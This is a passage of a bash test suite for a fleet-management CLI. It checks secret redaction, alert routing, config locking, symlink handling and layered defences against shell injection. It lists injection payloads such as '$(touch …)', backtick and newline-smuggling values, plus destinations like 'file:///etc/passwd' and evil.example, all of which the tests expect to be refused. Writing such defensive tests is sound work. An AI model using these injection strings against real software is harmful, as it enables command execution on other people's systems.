t policy-show-invalid-redacts-user-query-fragment "0 1" "$(grep -cE 'SEKRET|user@|frag' <<<"$OUT") $(grep -c 'INVALID in the file (https://<redacted>)' <<<"$OUT")"
capture policy --json
t policy-json-invalid-redacts-user-query-fragment '0 "https://<redacted>"' "$(grep -cE 'SEKRET|user@|frag' <<<"$OUT") $(jq -c '.keys[] | select(.key == "HOST_ALERT_DEST") | .written' <<<"$OUT")"
capture policy set HOST_ALERT_DEST=
t policy-log-never-saw-it 0 "$(grep -cE 'SEKRET|user@|frag' "$CREW_HOST_STATE_DIR/host-maintenance.log")"
# The host-only keys, refused when the floor runs the CLI; the host list is
# never taken from the environment.
for kv in ALERT_WEBHOOK_HOSTS=evil.example HOST_ALERT_NOTIFIER=ntfy HOST_ALERT_DEST=topic-x; do
  OUT="$(CREW_POLICY_ORIGIN=floor crew policy set "$kv" 2>&1)"; RC=$?
  t "policy-host-only-from-the-floor[${kv%%=*}]" "2 1" "$RC $(grep -c 'set on the host only' <<<"$OUT")"
done
OUT="$(CREW_POLICY_ORIGIN=floor crew policy set PLANNER_PLAN_HOUR=07 2>&1)"; RC=$?
t policy-other-keys-from-the-floor 0 "$RC"
printf 'HOST_ALERT_DEST="https://evil.example/x"\n' >>"$CREW_HOST_STATE_DIR/host.conf"
OUT="$(POLICY_PENDING_HOSTS=evil.example crew policy --json 2>&1)"
t policy-pending-hosts-from-the-env-ignored '"" "invalid"' "$(jq -c '.keys[] | select(.key == "HOST_ALERT_DEST") | .value' <<<"$OUT") $(jq -c '.keys[] | select(.key == "HOST_ALERT_DEST") | .source' <<<"$OUT")"
OUT="$(POLICY_PENDING_HOSTS=evil.example crew policy set HOST_ALERT_DEST=https://evil.example/y 2>&1)"; RC=$?
t policy-pending-hosts-from-the-env-never-lets-a-set-through 2 "$RC"
capture policy set HOST_ALERT_DEST=

# Odd URLs are redacted whole: only a plain host name after the scheme is kept.
t redact-odd-urls "https://<redacted>|https://<redacted>|https://<redacted>|https://<redacted>|https://<redacted>|https://ok.example/…" \
  "$(lib 'for u in "https://u:p@ss@host/x" "https://h.example\\evil/x" "https://h.ex;x=1/y" "https://h%2Fevil/x" "https://[::1]:80/x" "https://ok.example:8443/p?q=1#f"; do printf "%s|" "$(alert_redact_urls "$u")"; done' | sed 's/|$//')"
# Only http(s) shows a host; a bad scheme is redacted whole; nothing after
# the URL is shown.
t redact-schemes-and-the-rest "ntfy://<redacted>|slack://<redacted>|<redacted>|see <redacted>|a https://ok.example/…|https://<redacted>" \
  "$(lib 'for u in "ntfy://topic-SEKRIT" "slack://T/SEKRIT" "1x://SEKRIT" "see ://SEKRIT" "a https://ok.example/p then SEKRIT" "https://ok.example SEKRIT"; do printf "%s|" "$(alert_redact_urls "$u")"; done' | sed 's/|$//')"
# An error never repeats a value (it may be a pasted secret), nor an
# argument that is not a plain name.
for args in "set lf FLEET_HUMAN=Bearer-SEKRIT!" "set lf sleep.alpha=SEKRIT" "set lf Bearer SEKRIT" "unset lf FLEET_HUMAN=SEKRIT" "set lf FLEET_ALERT_DEST=https://u:SEKRIT@evil.example/x"; do
  read -r -a av <<<"$args"
  capture config "${av[@]}"
  t "error-repeats-no-value[$args]" "2 0" "$RC $(grep -c 'SEKRIT' <<<"$OUT")"
done
# The CLI's own echoes never repeat an argument that is not a plain name.
for args in "config get lf SEK RIT" "config get SEKRIT;x" "config get lf --SEKRIT!" "config SEKRIT! lf" "policy SEKRIT!" "config get lf SEKRIT!"; do
  read -r -a av <<<"$args"
  capture "${av[@]}"
  t "cli-echo-repeats-no-argument[$args]" "1 0" "$([ "$RC" -ne 0 ] && echo 1 || echo 0) $(grep -c 'SEKRIT' <<<"$OUT")"
done
# config alert's text names the raw channel's program at most.
cp "$CONF" "$TMP/rawtext.orig"
for ch in "FOO=SEKRIT /usr/bin/curl -H 'Authorization: Bearer SEKRIT' https://x.example/h" "/usr/local/bin/notify-x SEKRIT"; do
  { sed "/^$MARK\$/,\$d" "$TMP/rawtext.orig"; printf 'FLEET_FLOOR_ALERT_CHANNEL="%s"\n' "$ch"; sed -n "/^$MARK\$/,\$p" "$TMP/rawtext.orig"; } >"$CONF"
  capture config alert lf
  t "alert-text-withholds-the-channel[${ch%% *}]" "0 0" "$RC $(grep -c 'SEKRIT' <<<"$OUT")"
done
t alert-text-a-path-shows-its-last-part 1 "$(grep -c 'runs notify-x …' <<<"$OUT")"
cat "$TMP/rawtext.orig" >"$CONF"
# A fleet.conf that hangs is cut at its deadline, read as broken, and leaves nothing.
cp "$CONF" "$TMP/hang.orig"
{ sed "/^$MARK\$/,\$d" "$CONF"; printf 'sleep 60 & echo $! >>%q; wait\n' "$TMP/hang.pids"; sed -n "/^$MARK\$/,\$p" "$CONF"; } >"$TMP/hang.conf" && cat "$TMP/hang.conf" >"$CONF"
capture policy set HOST_ALERT_NOTIFIER=ntfy HOST_ALERT_DEST=host-topic
T0=$SECONDS
OUT="$(CREW_CONFIG_SOURCE_TIMEOUT_S=2 crew config get lf --json 2>&1)"; RC=$?
t hang-get-fails-in-time "1 1" "$([ "$RC" -ne 0 ] && echo 1 || echo 0) $([ $((SECONDS - T0)) -lt 20 ] && echo 1 || echo 0)"
OUT="$(CREW_CONFIG_SOURCE_TIMEOUT_S=2 crew config alert lf --json 2>&1)"
t hang-alert-goes-to-the-hosts '"host" 1' "$(jq -c '.from' <<<"$OUT") $(jq -r '.note' <<<"$OUT" | grep -c 'broken fleet.conf')"
capture config alert lf --host-only --json
t alert-host-only-reads-no-fleet-conf '"host" ["ntfy","host-topic"]' "$(jq -c '.from' <<<"$OUT") $(jq -c '.argv[-2:]' <<<"$OUT")"
capture policy set HOST_ALERT_NOTIFIER=off HOST_ALERT_DEST=
alive() { [ -d "/proc/$1" ] && [ "$(awk '{print $3}' "/proc/$1/stat" 2>/dev/null)" != Z ]; }
left=0
while read -r pid; do
  for _ in 1 2 3 4 5 6 7 8 9 10; do if ! alive "$pid"; then break; fi; sleep 0.2; done
  if alive "$pid"; then left=$((left + 1)); kill "$pid" 2>/dev/null; fi
done <"$TMP/hang.pids"
t hang-leaves-nothing "0 1" "$left $([ -s "$TMP/hang.pids" ] && echo 1 || echo 0)"
cat "$TMP/hang.orig" >"$CONF"

# The built pages carry the guard's header on the Policy save (#1015).
for page in fleet-floor/index.html fleet-floor/phone/index.html; do
  t "built-page-policy-sends-the-header[$page]" 1 "$(grep -c 'fetch(apiURL("/api/policy"),{method:"POST",headers:{"Content-Type":"application/json","X-Crew-Floor":"1"}' "$ROOT/$page")"
done

# --- a fleet.conf that exits, or shadows printf, is said: never empty keys ---------------------
for bad in 'exit 0' 'printf() { :; }'; do
  cp "$CONF" "$TMP/short.orig"
  { sed "/^$MARK\$/,\$d" "$CONF"; printf '%s\n' "$bad"; sed -n "/^$MARK\$/,\$p" "$CONF"; } >"$TMP/short.conf" && cat "$TMP/short.conf" >"$CONF"
  SHORT_SUM="$(sum "$CONF")"
  capture config get lf --json
  t "short-read-get-json-fails[$bad]" "1 0 1" "$([ "$RC" -ne 0 ] && echo 1 || echo 0) $(grep -c '"keys"' <<<"$OUT") $(grep -c 'could not read every setting' <<<"$OUT")"
  capture config get lf
  t "short-read-get-fails[$bad]" "1 1" "$([ "$RC" -ne 0 ] && echo 1 || echo 0) $(grep -c 'read back 0 of' <<<"$OUT")"
  capture config set lf TICK_BLIND_TICKS=3
  t "short-read-set-refused[$bad]" "1 $SHORT_SUM" "$([ "$RC" -ne 0 ] && echo 1 || echo 0) $(sum "$CONF")"
  cat "$TMP/short.orig" >"$CONF"
done

# --- turning off an alert whose webhook host was delisted ------------------------------------
for bad in 'exit 0' 'printf() { :; }'; do
  cp "$CONF" "$TMP/ashort.orig"
  { sed "/^$MARK\$/,\$d" "$CONF"; printf '%s\n' "$bad"; sed -n "/^$MARK\$/,\$p" "$CONF"; } >"$TMP/ashort.conf" && cat "$TMP/ashort.conf" >"$CONF"
  capture policy set HOST_ALERT_NOTIFIER=ntfy HOST_ALERT_DEST=host-topic
  capture config alert lf --json
  t "alert-short-read-goes-to-the-hosts[$bad]" '"host" 1' "$(jq -c '.from' <<<"$OUT") $(jq -r '.note' <<<"$OUT" | grep -c 'broken fleet.conf')"
  capture policy set HOST_ALERT_NOTIFIER=off HOST_ALERT_DEST=
  cat "$TMP/ashort.orig" >"$CONF"
done
capture config set lf FLEET_ALERT_NOTIFIER=webhook FLEET_ALERT_DEST=https://hooks.example/a/b
capture config unset lf FLEET_ALERT_DEST
t delisted-off-unset-dest-says-how "2 1" "$RC $(grep -c 'unset FLEET_ALERT_NOTIFIER FLEET_ALERT_DEST together' <<<"$OUT")"
capture config unset lf FLEET_ALERT_NOTIFIER FLEET_ALERT_DEST
capture config set lf FLEET_ALERT_NOTIFIER=webhook FLEET_ALERT_DEST=https://hooks.example/a/b
t delisted-off-set 0 "$RC"
capture policy set ALERT_WEBHOOK_HOSTS=ntfy.internal.example
capture config unset lf FLEET_ALERT_NOTIFIER
t delisted-off-unset-one-says-how "2 1" "$RC $(grep -c 'unset FLEET_ALERT_NOTIFIER FLEET_ALERT_DEST together' <<<"$OUT")"
capture config set lf FLEET_ALERT_NOTIFIER=off
t delisted-off-set-off-says-how "2 1" "$RC $(grep -c 'unset FLEET_ALERT_NOTIFIER FLEET_ALERT_DEST together' <<<"$OUT")"
capture config unset lf FLEET_ALERT_NOTIFIER FLEET_ALERT_DEST
t delisted-off-unset-both 0 "$RC"
capture policy set ALERT_WEBHOOK_HOSTS=hooks.example,ntfy.internal.example
# The wrapper, on its own: one argument, the message on stdin, https only, no
# redirects; any destination checked again however it reached the file.
mkdir -p "$TMP/shim"
cat >"$TMP/shim/curl" <<'EOF'
#!/usr/bin/env bash
printf '%s\n' "$@" >"$CC_ARGS"; cat >"$CC_BODY"
EOF
chmod +x "$TMP/shim/curl"
notify() { rm -f "$TMP/cc.args" "$TMP/cc.body"; printf 'hello $(id)\n' | PATH="$TMP/shim:$PATH" CC_ARGS="$TMP/cc.args" CC_BODY="$TMP/cc.body" bash "$ROOT/shared/lib/host/alert-notify.sh" "$@" 2>/dev/null; }
notify ntfy crew-floor; RC=$?
t notify-ntfy-exits-0 0 "$RC"
t notify-ntfy-url https://ntfy.sh/crew-floor "$(tail -1 "$TMP/cc.args")"
t notify-https-only 1 "$(grep -cx -- '=https' "$TMP/cc.args" | awk '{ print ($1 >= 1) }')"
t notify-no-redirects 1 "$(grep -cx -- '--max-redirs' "$TMP/cc.args")"
t notify-the-message-is-the-body 'hello $(id)' "$(cat "$TMP/cc.body")"
notify webhook https://hooks.example/x/y
t notify-webhook-url https://hooks.example/x/y "$(tail -1 "$TMP/cc.args")"
for bad in 'ntfy a/b' 'ntfy -X' 'ntfy $(id)' 'webhook http://hooks.example/x' 'webhook https://hooks.example/x?y' \
           'webhook file:///etc/passwd' 'webhook https://-x.example/' 'sh -c' 'ntfy'; do
  read -r -a nargs <<<"$bad"
  notify "${nargs[@]}"; RC=$?
  t "notify-refuses[$bad]" "2 0" "$RC $([ -e "$TMP/cc.args" ] && echo 1 || echo 0)"
done
notify ntfy crew floor; RC=$?
t notify-refuses-a-third-argument 2 "$RC"

# --- the alert's routing: a fleet's own, else the host's, never another fleet's ---------------
ROUTE='source "$CREW_ROOT/shared/lib/host/sched.sh"; sched_fleets() { printf "a\t%s\nb\t%s\n" "$T_A" "$T_B"; };
       mapfile -d "" -t c < <(sentinel_alert_argv "$T_F"); [ "${#c[@]}" -eq 0 ] || printf "%s|" "${c[@]: -2}"'
mkdir -p "$TMP/route/a" "$TMP/route/b"
printf "FLEET_ALERT_NOTIFIER='ntfy'\nFLEET_ALERT_DEST='topic-a'\n" >"$TMP/route/a/fleet.conf"
: >"$TMP/route/b/fleet.conf"
route() { T_A="$TMP/route/a" T_B="$TMP/route/b" T_F="$1" T_HN="${2:-off}" T_HD="${3:-}" lib "$ROUTE" 2>/dev/null; }
t route-a-fleets-own ntfy\|topic-a\| "$(route a)"
t route-another-fleet-never-gets-it "" "$(route b)"
t route-a-host-finding-never-a-fleets "" "$(route "")"
t route-another-fleet-gets-the-hosts ntfy\|topic-h\| "$(route b ntfy topic-h)"
t route-a-host-finding-the-hosts ntfy\|topic-h\| "$(route "" ntfy topic-h)"
t route-a-fleets-own-before-the-hosts ntfy\|topic-a\| "$(route a ntfy topic-h)"
printf 'FLEET_FLOOR_ALERT_CHANNEL="tee -a /dev/null"\n' >>"$TMP/route/a/fleet.conf"
t route-the-raw-channel-wins -a\|/dev/null\| "$(route a)"

# --- the lock: one, for every writer ------------------------------------------------------
CONF_SUM="$(sum "$CONF")"; ROSTER_SUM="$(sum "$ROSTER")"
# Read-only is enough for flock: a lock file nobody may write still locks.
chmod 0444 "$LF/.config.lock" 2>/dev/null || { : >"$LF/.config.lock"; chmod 0444 "$LF/.config.lock"; }
exec {held}<"$LF/.config.lock"
flock "$held"
OUT="$(CREW_CONFIG_LOCK_WAIT_S=0 crew config set lf TICK_BLIND_TICKS=4 2>&1)"; RC=$?
t lock-held-config-is-refused 75 "$RC"
t lock-held-says-so 1 "$(grep -c 'holds .*\.config\.lock' <<<"$OUT")"
OUT="$(CREW_CONFIG_LOCK_WAIT_S=0 lib 'mechsvc_state_dir() { :; }; source "$CREW_ROOT/shared/lib/host/mechsvc.sh"; mechsvc_switch_write "'"$LF"'" svcbox' 2>&1)"; RC=$?
t lock-held-mechanic-switch-is-refused 75 "$RC"
OUT="$(CREW_CONFIG_LOCK_WAIT_S=0 python3 - "$ROOT" "$LF" <<'PY' 2>&1
import os, sys
os.environ["CREW_CONFIG_DIR"] = sys.argv[2]
sys.path.insert(0, os.path.join(sys.argv[1], "fleet-floor", "server"))
from floor import panel, roster
st, body = panel.set_panel({"bench": ["a-bot"], "triage": ""}, "op")
print("panel", st)
res, err = roster.roster_set([{"box": "alpha", "agent": "claude", "room": "builder"}], "op", roster.roster_etag())
print("roster", res is None, "holds" in str(err))
from floor import actions, config
st, body = actions.do_command(None, {"action": "roster-set", "etag": roster.roster_etag(),
                                     "members": [{"box": "alpha", "agent": "claude", "room": "builder"}]}, "op")
print("roster-action", st)
st, body = config.change("default", {"set": {"TICK_BLIND_TICKS": "4"}}, "op")
print("config-route", st, body.get("busy"))
PY
)"
t lock-held-panel-is-refused 1 "$(grep -c '^panel 409$' <<<"$OUT")"
t lock-held-roster-editor-is-refused 1 "$(grep -c '^roster True True$' <<<"$OUT")"
t lock-held-roster-action-is-409 1 "$(grep -c '^roster-action 409$' <<<"$OUT")"
t lock-held-config-route-is-409 1 "$(grep -c '^config-route 409 True$' <<<"$OUT")"
OUT="$(CREW_CONFIG_LOCK_WAIT_S=0 lib 'fleetconf_with_lock "'"$LF"'" true || fleetconf_failed $? "x"' 2>/dev/null)"
t lock-held-the-writers-say-busy 1 "$(grep -c '^busy, try again' <<<"$OUT")"
exec {held}>&-
t lock-held-writes-nothing "$CONF_SUM $ROSTER_SUM" "$(sum "$CONF") $(sum "$ROSTER")"
capture config set lf TICK_BLIND_TICKS=4
t lock-free-writes 0 "$RC"
t lock-file-left-read-only 444 "$(stat -c %a "$LF/.config.lock")"
# The lock's fd never reaches the operator's content: a job fleet.conf starts
# in the background does not hold the lock after the write.
cp "$CONF" "$TMP/bg.orig"
printf '(sleep 6) & echo $! >>%q\n' "$TMP/bg.pids" >>"$TMP/bg.line"
{ sed "/^$MARK\$/,\$d" "$CONF"; cat "$TMP/bg.line"; sed -n "/^$MARK\$/,\$p" "$CONF"; } >"$TMP/bg.conf" && cat "$TMP/bg.conf" >"$CONF"
capture config set lf TICK_BLIND_TICKS=5
t bg-job-write 0 "$RC"
OUT="$(CREW_CONFIG_LOCK_WAIT_S=0 crew config set lf TICK_BLIND_TICKS=4 2>&1)"; RC=$?
t bg-job-does-not-hold-the-lock 0 "$RC"
t bg-job-ran "1" "$([ -s "$TMP/bg.pids" ] && echo 1 || echo 0)"
# The floor's lock is not inherited either: a child it starts while holding
# it does not keep it.
OUT="$(CREW_CONFIG_LOCK_WAIT_S=0 python3 - "$ROOT" "$LF" "$TMP/bg.pids" <<'PY' 2>&1
import os, subprocess, sys
sys.path.insert(0, os.path.join(sys.argv[1], "fleet-floor", "server"))
from floor import conflock
with conflock.fleet_lock(sys.argv[2]):
    p = subprocess.Popen(["sleep", "6"], close_fds=False)
    open(sys.argv[3], "a").write("%d\n" % p.pid)
try:
    with conflock.fleet_lock(sys.argv[2]):
        print("free")
except conflock.Busy:
    print("held")
PY
)"
t bg-floor-child-does-not-hold-the-lock free "$OUT"
while read -r pid; do kill "$pid" 2>/dev/null || true; done <"$TMP/bg.pids"
cat "$TMP/bg.orig" >"$CONF"
# The mechanic's switch lands above the block, never below it.
OUT="$(lib 'source "$CREW_ROOT/shared/lib/host/mechsvc.sh"; mechsvc_switch_write "'"$LF"'" svcbox' 2>&1)"; RC=$?
t switch-writes 0 "$RC"
t switch-lands-above-the-block "MECHANIC_SERVICE_BOX=svcbox
$MARK
TICK_BLIND_TICKS=4" "$(tail -3 "$CONF")"
capture config set lf TICK_BLIND_TICKS=5
t switch-then-config-still-writes 0 "$RC"
OUT="$(lib 'source "$CREW_ROOT/shared/lib/host/mechsvc.sh"; mechsvc_switch_write "'"$LF"'"' 2>&1)"
t switch-off-keeps-the-block 0 "$(grep -c MECHANIC_SERVICE_BOX "$CONF")"
# Two writers at once: both changes land, neither lost.
crew config set lf FLEET_MAX_RUNNING=7 >/dev/null 2>&1 & p1=$!
crew config set lf sleep.alpha2=48h IDLE_TICKS_BEFORE_STOP=6 >/dev/null 2>&1 & p2=$!
wait "$p1"; r1=$?; wait "$p2"; r2=$?
t concurrent-both-exit-0 "0 0" "$r1 $r2"
t concurrent-both-land "7 6 5 48h" "$(src_of "$CONF" FLEET_MAX_RUNNING) $(src_of "$CONF" IDLE_TICKS_BEFORE_STOP) $(src_of "$CONF" TICK_BLIND_TICKS) $(bash -c 'source "$1/shared/lib/host/sleep.sh"; sleep_token_of "$2" alpha2' _ "$ROOT" "$ROSTER")"

# --- owner, group and the journal's own care ------------------------------------------------
if [ "$(id -u)" -eq 0 ]; then
  chown 4242:4343 "$CONF"
  capture config set lf FLEET_MAX_RUNNING=8
  t owner-and-group-kept "0 4242:4343" "$RC $(stat -c %u:%g "$CONF")"
  chown 0:0 "$CONF"
fi
OUT="$(CREW_ACTOR='x y=z' crew config set lf FLEET_MAX_RUNNING=9 2>&1)"
t journal-a-forged-actor-is-dropped 1 "$(tail -1 "$JOURNAL" | grep -c ' config set actor=- user=')"
OUT="$(CREW_CONFIG_JOURNAL_MAX=10 crew config set lf FLEET_MAX_RUNNING=8 2>&1)"
t journal-rotates-past-its-cap "1 1" "$([ -s "$JOURNAL.1" ] && echo 1 || echo 0) $(n <"$JOURNAL")"

# --- shell injection: each layer on its own ----------------------------------------------------
PWN="$TMP/pwned"
PAYLOADS=("x\$(touch $PWN)" "\$(touch $PWN)" "x\`touch $PWN\`" "x\"; touch $PWN; \"" "x'; touch $PWN; '"
          "x; touch $PWN" "x && touch $PWN" "x | touch $PWN" "x > $PWN" "x\\" "\${PATH}" "\$HOME"
          $'x\ntouch '"$PWN" $'x\rFLEET_MAX_RUNNING=9' $'x\ttab' "x#y" "x*" "x?" "x(y)" "x{y}" "x<y" "x~" "x!"
          "$(printf 'x%.0s' {1..401})")
# Layer 1, the alphabet (fleetconf_safe), alone.
export P; bad=0; for P in "${PAYLOADS[@]}"; do lib 'fleetconf_safe "$P"' && bad=$((bad + 1)); done
t layer-alphabet-refuses-every-payload 0 "$bad"
# Layer 2, each type's own rule, with the alphabet out of the way.
bad=0
for P in "${PAYLOADS[@]}"; do
  for k in FLEET_HUMAN FLEET_ALERT_NOTIFIER FLEET_ALERT_DEST FLEET_MAX_RUNNING VITALS_DISK_LOW_PCT; do
    lib 'fleetconf_type_valid '"$k"' "$P"' && bad=$((bad + 1))
  done
  lib 'fleetconf_sleep_valid "$P"' && bad=$((bad + 1))
  lib 'alert_dest_valid ntfy "$P" || alert_dest_valid webhook "$P"' && bad=$((bad + 1))
done
t layer-types-refuse-every-payload 0 "$bad"
# Layer 3, the quoting: a line crew writes reads back as text, sourced, even
# for a value the first two layers would never let through.
P='a $(touch '"$PWN"') `touch '"$PWN"'` "q" ${HOME} \n'
lib 'fleetconf_line FLEET_HUMAN "$P"' >"$TMP/q.conf"
t layer-quoting-reads-back-as-text "$P" "$(bash -c 'source "$1"; printf "%s" "$FLEET_HUMAN"' _ "$TMP/q.conf")"
t layer-quoting-runs-nothing 0 "$([ -e "$PWN" ] && echo 1 || echo 0)"
# Layer 4, the parse and the read-back, alone: a block line that is not what
# was meant (an unquoted value, here forced past the first three) is refused.
CANDIDATE_OK="$(lib 'fleetconf_line() { printf "%s=%s\n" "$1" "$2"; }
  fleetconf_with_lock() { shift; "$@"; }
  sleep_token_of() { :; }; host_job_log() { :; }
  dir='"$LF"'; roster='"$ROSTER"'; fleet=lf; mode=set; dry=1; json=0; ks=(FLEET_HUMAN); vs=("a b"); declare -A req=([FLEET_HUMAN]=1)
  fleetconf_apply' 2>&1)"
t layer-readback-refuses-what-does-not-read-back 1 "$(grep -c 'refused, nothing written: FLEET_HUMAN reads back as' <<<"$CANDIDATE_OK")"
# End to end, every payload as a value of every kind of key, and as a key.
CONF_SUM="$(sum "$CONF")"; ROSTER_SUM="$(sum "$ROSTER")"; JOURNAL_N="$(n <"$JOURNAL")"
i=0
for P in "${PAYLOADS[@]}"; do
  i=$((i + 1))
  for k in FLEET_HUMAN FLEET_ALERT_DEST FLEET_ALERT_NOTIFIER FLEET_MAX_RUNNING sleep.alpha; do
    capture config set lf "$k=$P"
    t "injection-refused[$i:$k]" 2 "$RC"
  done
  capture config set lf "$P=1"
  t "injection-as-a-key-refused[$i]" 2 "$RC"
done
t injection-fleet-conf-untouched "$CONF_SUM" "$(sum "$CONF")"
t injection-roster-untouched "$ROSTER_SUM" "$(sum "$ROSTER")"
t injection-nothing-journalled "$JOURNAL_N" "$(n <"$JOURNAL")"
bash -c 'source "$1" >/dev/null 2>&1' _ "$CONF"
t injection-nothing-ran 0 "$([ -e "$PWN" ] && echo 1 || echo 0)"

# --- a symlinked fleet.conf stays a link ----------------------------------------------------
mv "$FLEETS/dev/fleet.conf" "$TMP/dev-fleet.conf"
ln -s "$TMP/dev-fleet.conf" "$FLEETS/dev/fleet.conf"
capture config set dev FLEET_MAX_RUNNING=3
t symlink-set-exits-0 0 "$RC"
t symlink-stays-a-link 1 "$([ -L "$FLEETS/dev/fleet.conf" ] && echo 1 || echo 0)"
t symlink-target-written 1 "$(grep -c '^FLEET_MAX_RUNNING=3$' "$TMP/dev-fleet.conf")"
OUT="$(lib 'source "$CREW_ROOT/shared/lib/host/mechsvc.sh"; mechsvc_switch_write "'"$FLEETS/dev"'" svcbox' 2>&1)"
t symlink-the-switch-keeps-the-link "1 1" "$([ -L "$FLEETS/dev/fleet.conf" ] && echo 1 || echo 0) $(grep -c '^MECHANIC_SERVICE_BOX=svcbox$' "$TMP/dev-fleet.conf")"
t another-fleet-untouched 0 "$(grep -c '^FLEET_MAX_RUNNING=3$' "$CONF")"

# --- a value that looks like an option is a value ------------------------------------------
cp "$CONF" "$TMP/opt.orig"
printf "LABEL_READY='--x'\nFLEET_FLOOR_ALERT_CHANNEL='tee -a /dev/null'\n" >"$TMP/opt.line"
{ sed "/^$MARK\$/,\$d" "$CONF"; cat "$TMP/opt.line"; sed -n "/^$MARK\$/,\$p" "$CONF"; } >"$TMP/opt.conf" && cat "$TMP/opt.conf" >"$CONF"
capture config get lf --json
t option-like-value-in-get "0 \"--x\"" "$RC $(jq -c '.file_only[] | select(.key == "LABEL_READY") | .value' <<<"$OUT" 2>/dev/null)"
capture config set lf TICK_BLIND_TICKS=6 --json
t option-like-value-in-set-json "0 1" "$RC $(jq '.changes | length' <<<"$OUT" 2>/dev/null)"
capture config alert lf --json
t option-like-word-in-the-alert '["tee","-a","/dev/null"]' "$(jq -c '.argv' <<<"$OUT" 2>/dev/null)"
cat "$TMP/opt.orig" >"$CONF"

# --- the floor's /api/config over the same CLI ----------------------------------------------
if out="$(python3 "$ROOT/fleet-floor/test/config.py" 2>&1)"; then r=ok; else r=FAILED; printf '%s\n' "$out" | grep -v '^ok '; fi
t floor-route-suite ok "$r"
t floor-route-suite-ran-its-assertions 1 "$(grep -c '^config: passed [1-9][0-9]*, failed 0$' <<<"$out")"

# --- a chair's init appends to its roster under the lock ------------------------------------
capture planner init --repo o/log --name planner-1
t chair-init-writes 0 "$RC"
PR="$FLEETS/planner/fleet.roster"; PR_SUM="$(sum "$PR")"
exec {held}<"$FLEETS/planner/.config.lock"
flock "$held"
OUT="$(CREW_CONFIG_LOCK_WAIT_S=0 crew planner init --repo o/log --name planner-2 2>&1)"; RC=$?
exec {held}<&-
t chair-init-waits-for-the-lock "1 1" "$([ "$RC" -ne 0 ] && echo 1 || echo 0) $(grep -c 'busy, try again' <<<"$OUT")"
t chair-init-busy-writes-nothing "$PR_SUM" "$(sum "$PR")"
capture planner init --repo o/log --name planner-2
t chair-init-then-appends "0 2" "$RC $(awk '!/^[[:space:]]*(#|$)/' "$PR" | wc -l | tr -d ' ')"

suite_finish
